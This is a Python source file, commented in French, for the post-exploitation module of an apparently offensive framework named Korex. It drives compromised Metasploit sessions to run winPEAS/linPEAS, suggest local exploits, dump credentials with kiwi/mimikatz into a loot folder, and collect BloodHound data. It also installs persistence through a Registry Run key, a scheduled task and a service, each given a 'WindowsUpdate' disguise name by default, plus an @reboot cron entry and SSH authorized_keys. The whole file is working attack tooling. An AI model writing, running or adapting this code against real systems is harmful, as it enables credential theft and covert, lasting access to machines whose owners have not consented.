#!/usr/bin/env python3
# Korex - Post-Exploitation Module

import os
import sys
import time
import argparse
from typing import List, Dict, Any, Optional

from utils.ascii_art import (
    show_module_banner,
    print_color,
    print_success,
    print_error,
    print_info,
    print_warning,
    clear_screen
)
from utils.helpers import (
    ensure_dir,
    get_timestamp,
    random_string
)
from utils.subprocess_wrapper import safe_subprocess, check_tool_available
from utils.logger import log
from core.config_manager import ConfigManager
from core.session import SessionManager

class PostExploitationModule:
    """
    Module de post-exploitation
    Énumération, privesc, persistence, mimikatz, etc.
    """
    
    def __init__(self):
        """Initialisation du module de post-exploitation"""
        self.config = ConfigManager()
        self.session_manager = SessionManager()
        self.name = "Post-Exploitation"
        self.description = "Énumération, privesc, persistence"
        
        # Répertoire de loot
        self.loot_dir = ensure_dir(self.config.get('PATHS', 'loot_dir'))
        
        # Chemins des outils
        self.tools = {
            'winpeas': '/usr/share/windows-resources/winpeas/winPEAS.exe',
            'linpeas': '/usr/share/peass/linpeas.sh',
            'mimikatz': '/usr/share/windows-resources/mimikatz/x64/mimikatz.exe',
            'bloodhound': '/usr/bin/bloodhound'
        }
    
    def run(self):
        """Point d'entrée principal en mode interactif"""
        clear_screen()
        show_module_banner('postex')
        
        while True:
            # Mettre à jour les sessions
            self.session_manager.update_all()
            
            self.show_menu()
            choice = input("\nPostEx > ").strip().lower()
            
            if choice in ['back', 'b', '0']:
                break
            elif choice in ['1', 'enum']:
                self.run_enum()
            elif choice in ['2', 'privesc']:
                self.run_privesc()
            elif choice in ['3', 'creds']:
                self.dump_credentials()
            elif choice in ['4', 'persist']:
                self.install_persistence()
            elif choice in ['5', 'bloodhound']:
                self.run_bloodhound()
            elif choice in ['help', 'h']:
                self.show_help()
            else:
                print_error(f"Option invalide: {choice}")
    
    def show_menu(self):
        """Affiche le menu du module"""
        active_count = self.session_manager.get_active_count()
        
        print_color(f"""
     ═══════════════════════════════════════════════
                POST-EXPLOITATION MENU              
     ═══════════════════════════════════════════════
       Sessions actives: {active_count}                              
     ═══════════════════════════════════════════════
                                                    
       [1] 🔍 Énumération système                   
       [2] ⬆️ Escalade de privilèges               
       [3] 🔑 Dump des credentials                  
       [4] 💾 Persistence                           
       [5] 🧬 BloodHound collector                  
                                                    
       [0] 🔙 Retour                                 
       [help] ❓ Aide                                
                                                    
     ═══════════════════════════════════════════════
        """, "magenta")
    
    def select_session(self) -> Optional[str]:
        """
        Demande à l'utilisateur de sélectionner une session
        
        Returns:
            Optional[str]: ID de session ou None
        """
        self.session_manager.display_sessions()
        
        session_id = input("\nID de la session: ").strip().upper()
        
        if not session_id:
            return None
        
        return session_id
    
    def run_enum(self):
        """Lance une énumération système"""
        session_id = self.select_session()
        if not session_id:
            return
        
        print_info(f"Énumération de la session {session_id}...")
        
        # Déterminer l'OS selon le type de session
        if session_id.startswith('MSF'):
            # Windows ou Linux?
            print_info("Vérification de l'OS...")
            
            # Tenter de déterminer l'OS
            result = self.session_manager.interact_with_session(session_id, "sysinfo")
            
            if 'Windows' in str(result):
                self.run_windows_enum(session_id)
            else:
                self.run_linux_enum(session_id)
        
        elif session_id.startswith('EMP'):
            # Empire - généralement Windows
            self.run_windows_enum_empire(session_id)
        else:
            print_error("Session non supportée")
    
    def run_windows_enum(self, session_id: str):
        """
        Énumération Windows avec winPEAS
        
        Args:
            session_id (str): ID de session
        """
        winpeas_path = self.tools['winpeas']
        
        if not os.path.exists(winpeas_path):
            print_warning("winPEAS non trouvé, téléchargement...")
            # Télécharger winPEAS
            cmd = ["wget", "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEAS.exe", 
                   "-O", winpeas_path]
            safe_subprocess(cmd, capture_output=True)
        
        # Uploader winPEAS
        remote_path = "C:\\Windows\\Temp\\winPEAS.exe"
        upload_cmd = f"upload {winpeas_path} {remote_path}"
        
        print_info("Upload de winPEAS...")
        self.session_manager.interact_with_session(session_id, upload_cmd)
        
        # Exécuter winPEAS
        output_file = f"C:\\Windows\\Temp\\winpeas_{get_timestamp()}.txt"
        exec_cmd = f"execute -f {remote_path} -a \" > {output_file}\""
        
        print_info("Exécution de winPEAS (peut prendre du temps)...")
        self.session_manager.interact_with_session(session_id, exec_cmd)
        
        # Downloader le résultat
        local_file = os.path.join(self.loot_dir, f"winpeas_{get_timestamp()}.txt")
        download_cmd = f"download {output_file} {local_file}"
        
        print_info("Récupération des résultats...")
        self.session_manager.interact_with_session(session_id, download_cmd)
        
        if os.path.exists(local_file):
            print_success(f"Résultats sauvegardés: {local_file}")
            
            # Afficher un extrait
            with open(local_file, 'r') as f:
                content = f.read()
                print_color("\n📊 EXTRAIT DES RÉSULTATS:", "cyan", True)
                print(content[:500] + "..." if len(content) > 500 else content)
    
    def run_linux_enum(self, session_id: str):
        """
        Énumération Linux avec linPEAS
        
        Args:
            session_id (str): ID de session
        """
        linpeas_path = self.tools['linpeas']
        
        if not os.path.exists(linpeas_path):
            print_warning("linPEAS non trouvé, téléchargement...")
            # Télécharger linPEAS
            cmd = ["wget", "https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh",
                   "-O", linpeas_path]
            safe_subprocess(cmd, capture_output=True)
            os.chmod(linpeas_path, 0o755)
        
        # Uploader linPEAS
        remote_path = "/tmp/linpeas.sh"
        upload_cmd = f"upload {linpeas_path} {remote_path}"
        
        print_info("Upload de linPEAS...")
        self.session_manager.interact_with_session(session_id, upload_cmd)
        
        # Rendre exécutable
        chmod_cmd = f"shell chmod +x {remote_path}"
        self.session_manager.interact_with_session(session_id, chmod_cmd)
        
        # Exécuter linPEAS
        output_file = f"/tmp/linpeas_{get_timestamp()}.txt"
        exec_cmd = f"shell {remote_path} > {output_file}"
        
        print_info("Exécution de linPEAS...")
        self.session_manager.interact_with_session(session_id, exec_cmd)
        
        # Downloader le résultat
        local_file = os.path.join(self.loot_dir, f"linpeas_{get_timestamp()}.txt")
        download_cmd = f"download {output_file} {local_file}"
        
        print_info("Récupération des résultats...")
        self.session_manager.interact_with_session(session_id, download_cmd)
        
        if os.path.exists(local_file):
            print_success(f"Résultats sauvegardés: {local_file}")
    
    def run_windows_enum_empire(self, session_id: str):
        """Énumération avec Empire"""
        print_info("Énumération avec Empire (à implémenter)")
    
    def run_privesc(self):
        """Lance une vérification d'escalade de privilèges"""
        session_id = self.select_session()
        if not session_id:
            return
        
        print_info(f"Vérification des possibilités d'escalade sur {session_id}...")
        
        # Suggestions simples
        if session_id.startswith('MSF'):
            # Utiliser le module suggester
            cmd = "run post/multi/recon/local_exploit_suggester"
            result = self.session_manager.interact_with_session(session_id, cmd)
            
            print_color("\n📊 SUGGESTIONS D'EXPLOITS LOCAUX:", "cyan", True)
            print(result)
    
    def dump_credentials(self):
        """Dump des credentials avec Mimikatz"""
        session_id = self.select_session()
        if not session_id:
            return
        
        print_info("Dump des credentials...")
        
        if session_id.startswith('MSF'):
            # Utiliser kiwi/mimikatz via Metasploit
            print_info("Chargement de kiwi (mimikatz)...")
            self.session_manager.interact_with_session(session_id, "load kiwi")
            
            # Dumper les credentials
            result = self.session_manager.interact_with_session(session_id, "creds_all")
            
            # Sauvegarder
            timestamp = get_timestamp()
            creds_file = os.path.join(self.loot_dir, f"creds_{timestamp}.txt")
            
            with open(creds_file, 'w') as f:
                f.write(str(result))
            
            print_success(f"Credentials sauvegardés: {creds_file}")
            
            # Afficher un extrait
            print_color("\n📊 CREDENTIALS TROUVÉS:", "cyan", True)
            print(str(result)[:500])
    
    def install_persistence(self):
        """Installe une persistence sur la session"""
        session_id = self.select_session()
        if not session_id:
            return
        
        print_info("Options de persistence:")
        print("  [1] Registry Run Key (Windows)")
        print("  [2] Scheduled Task (Windows)")
        print("  [3] Service (Windows)")
        print("  [4] Cron job (Linux)")
        print("  [5] SSH authorized_keys (Linux)")
        
        choice = input("Choix: ").strip()
        
        if choice == '1':
            self.persistence_registry(session_id)
        elif choice == '2':
            self.persistence_schtasks(session_id)
        elif choice == '3':
            self.persistence_service(session_id)
        elif choice == '4':
            self.persistence_cron(session_id)
        elif choice == '5':
            self.persistence_ssh(session_id)
    
    def persistence_registry(self, session_id: str):
        """Persistence via Registry Run key"""
        payload_path = input("Chemin du payload sur la cible: ").strip()
        key_name = input("Nom de la clé (défaut: WindowsUpdate): ").strip() or "WindowsUpdate"
        
        cmd = f"reg setval -k 'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -v {key_name} -d '{payload_path}'"
        
        print_info("Installation de la persistence...")
        self.session_manager.interact_with_session(session_id, cmd)
        print_success("Persistence installée (Registry Run)")
    
    def persistence_schtasks(self, session_id: str):
        """Persistence via Scheduled Task"""
        payload_path = input("Chemin du payload sur la cible: ").strip()
        task_name = input("Nom de la tâche (défaut: WindowsUpdateTask): ").strip() or "WindowsUpdateTask"
        
        cmd = f"shell schtasks /create /tn {task_name} /tr {payload_path} /sc daily /st 09:00"
        
        print_info("Installation de la persistence...")
        self.session_manager.interact_with_session(session_id, cmd)
        print_success("Persistence installée (Scheduled Task)")
    
    def persistence_service(self, session_id: str):
        """Persistence via Service"""
        payload_path = input("Chemin du payload sur la cible: ").strip()
        service_name = input("Nom du service (défaut: WindowsUpdateService): ").strip() or "WindowsUpdateService"
        
        cmd = f"shell sc create {service_name} binPath= {payload_path} start= auto"
        
        print_info("Installation de la persistence...")
        self.session_manager.interact_with_session(session_id, cmd)
        print_success("Persistence installée (Service)")
    
    def persistence_cron(self, session_id: str):
        """Persistence via Cron (Linux)"""
        payload_path = input("Chemin du payload sur la cible: ").strip()
        
        cmd = f'shell (crontab -l 2>/dev/null; echo "@reboot {payload_path}") | crontab -'
        
        print_info("Installation de la persistence...")
        self.session_manager.interact_with_session(session_id, cmd)
        print_success("Persistence installée (Cron)")
    
    def persistence_ssh(self, session_id: str):
        """Persistence via SSH authorized_keys"""
        pubkey_file = input("Fichier de clé publique: ").strip()
        
        if not os.path.exists(pubkey_file):
            print_error("Fichier non trouvé")
            return
        
        with open(pubkey_file, 'r') as f:
            pubkey = f.read().strip()
        
        # Uploader la clé
        cmd = f'shell echo "{pubkey}" >> ~/.ssh/authorized_keys'
        
        print_info("Installation de la persistence...")
        self.session_manager.interact_with_session(session_id, cmd)
        print_success("Persistence installée (SSH authorized_keys)")
    
    def run_bloodhound(self):
        """Lance un collecteur BloodHound"""
        session_id = self.select_session()
        if not session_id:
            return
        
        print_info("Collecte des données BloodHound...")
        
        if session_id.startswith('MSF'):
            # Utiliser le module BloodHound
            cmd = "run post/windows/gather/bloodhound"
            result = self.session_manager.interact_with_session(session_id, cmd)
            
            # Chercher les fichiers générés
            time.sleep(2)
            
            # Télécharger les fichiers zip
            download_cmd = "download *.zip"
            self.session_manager.interact_with_session(session_id, download_cmd)
            
            print_success("Données BloodHound collectées")
            print_info("Importez les fichiers .zip dans BloodHound")
    
    def show_help(self):
        """Affiche l'aide du module"""
        print_color("""
    POST-EXPLOITATION - AIDE
    ═════════════════════════

    Commandes disponibles:
      enum      → Énumération système (winPEAS/linPEAS)
      privesc   → Suggestions d'escalade de privilèges
      creds     → Dump des credentials (Mimikatz)
      persist   → Installer une persistence
      bloodhound→ Collecter des données pour BloodHound
      back      → Retour au menu principal
      help      → Cette aide

    Outils utilisés:
      • winPEAS/linPEAS: Énumération
      • Mimikatz: Dump de credentials
      • BloodHound: Analyse AD

    Exemples:
      • Énumération Windows: enum → choisir session Windows
      • Dump creds: creds → session
      • Persistence: persist → choisir méthode
        """, "yellow")
    
    def run_command_mode(self, args: List[str]):
        """
        Mode commande unique
        
        Args:
            args (List[str]): Arguments de la ligne de commande
        """
        parser = argparse.ArgumentParser(description='Post-exploitation')
        parser.add_argument('--session', required=True, help='ID de session')
        parser.add_argument('--module', choices=['winpeas', 'linpeas', 'mimikatz', 'bloodhound'], 
                           help='Module à exécuter')
        parser.add_argument('--upload', help='Fichier à uploader')
        parser.add_argument('--download', help='Fichier à downloader')
        parser.add_argument('--persist', choices=['registry', 'task', 'service', 'cron', 'ssh'],
                           help='Méthode de persistence')
        
        try:
            parsed = parser.parse_args(args)
            
            if parsed.module == 'winpeas':
                self.run_windows_enum(parsed.session)
            elif parsed.module == 'linpeas':
                self.run_linux_enum(parsed.session)
            elif parsed.module == 'mimikatz':
                # Appeler dump_credentials pour cette session
                original_session = self.session_manager.current_session
                self.session_manager.current_session = parsed.session
                self.dump_credentials()
                self.session_manager.current_session = original_session
            elif parsed.module == 'bloodhound':
                # Appeler run_bloodhound pour cette session
                original_session = self.session_manager.current_session
                self.session_manager.current_session = parsed.session
                self.run_bloodhound()
                self.session_manager.current_session = original_session
            elif parsed.upload:
                # Uploader un fichier
                if os.path.exists(parsed.upload):
                    remote = input("Chemin distant: ").strip()
                    cmd = f"upload {parsed.upload} {remote}"
                    self.session_manager.interact_with_session(parsed.session, cmd)
                else:
                    print_error(f"Fichier {parsed.upload} non trouvé")
            elif parsed.download:
                # Downloader un fichier
                local = input("Chemin local: ").strip()
                cmd = f"download {parsed.download} {local}"
                self.session_manager.interact_with_session(parsed.session, cmd)
        
        except SystemExit:
            pass
        except Exception as e:
            print_error(f"Erreur: {e}")


# Instance globale
_postex = None

def run():
    """Point d'entrée pour le module"""
    global _postex
    if _postex is None:
        _postex = PostExploitationModule()
    _postex.run()

def run_command_mode(args):
    """Mode commande unique"""
    global _postex
    if _postex is None:
        _postex = PostExploitationModule()
    _postex.run_command_mode(args)